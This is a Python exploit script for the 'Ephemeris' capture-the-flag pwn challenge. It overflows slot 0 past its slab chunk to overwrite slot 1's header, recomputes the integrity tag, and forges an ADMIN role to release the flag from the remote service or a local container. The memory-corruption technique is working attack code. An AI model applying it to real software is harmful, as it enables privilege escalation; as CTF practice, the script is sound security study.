#!/usr/bin/env python3
"""Ephemeris (pwn, 250) — resize() lets a record's declared size exceed the
0x34-byte data area, and set() only checks the write against that declared size.
So slot 0 can write past its 0x40-byte slab chunk and rewrite slot 1's header
(used, role, size, tag).  Forge role=ADMIN(7) with a recomputed integrity tag
and `activate 1` releases the key.

Slab (16 slots x 0x40, calloc'd):
    +0x00 u16 used      +0x01 u8 role      +0x02 u16 size
    +0x04 u32 tag       +0x08 data[0x34]
tag(id, role, size) = rotl13( ((id*0x100+role) ^ 0x5bd1e995) * K
                              ^ size * K ) ^ 0xc0ffee11,   K = 0x9e3779b1
"""
import socket
import struct
import subprocess
import sys
import time

HOST = "ctf.schlisa.org"
PORT = 32531


def tag(rid, role, size):
    K = 0x9E3779B1  # -0x61c8864f mod 2^32
    v = (((rid * 0x100 + role) ^ 0x5BD1E995) * K) & 0xFFFFFFFF
    v ^= (size * K) & 0xFFFFFFFF
    v &= 0xFFFFFFFF
    v = ((v << 13) | (v >> 19)) & 0xFFFFFFFF
    return v ^ 0xC0FFEE11


def payload():
    hdr = struct.pack("<BBHI", 1, 7, 0, tag(1, 7, 0))  # slot1: used, ADMIN, size=0
    return b"\x00" * 0x38 + hdr


class Conn:
    def __init__(self, local=False):
        if local:
            self.p = subprocess.Popen(
                ["docker", "run", "--rm", "-i", "--platform", "linux/amd64",
                 "--network", "none", "-e", "FLAG=LISATHON{local_test_ephemeris_key}",
                 "-v", "./files/ephemeris:/w:ro", "fission-qa-clang18:noble", "/w/ephemeris"],
                stdin=subprocess.PIPE, stdout=subprocess.PIPE)
            self.f = self.p.stdout
            self.s = None
        else:
            self.s = socket.create_connection((HOST, PORT), timeout=15)

    def recvline(self):
        buf = b""
        while True:
            c = self.s.recv(1) if self.s else self.f.read(1)
            if not c:
                return buf.decode("latin1")
            buf += c
            if c == b"\n":
                return buf.decode("latin1")

    def cmd(self, line):
        if self.s:
            time.sleep(0.2)
            self.s.sendall(line.encode() + b"\n")
        else:
            self.p.stdin.write(line.encode() + b"\n")
            self.p.stdin.flush()
        return self.recvline()


def main():
    local = len(sys.argv) > 1 and sys.argv[1] == "local"
    c = Conn(local)
    c.recvline()  # banner
    c.recvline()  # commands line
    c.recvline()  # slots=...
    print(c.cmd("alloc 16").strip())
    print(c.cmd("resize 0 4096").strip())
    print(c.cmd("set 0 " + payload().hex()).strip())
    out = c.cmd("activate 1")
    print(out.strip())
    c.cmd("quit")
    i = out.find("LISATHON{")
    if i >= 0:
        print(out[i:out.find("}", i) + 1])


if __name__ == "__main__":
    main()
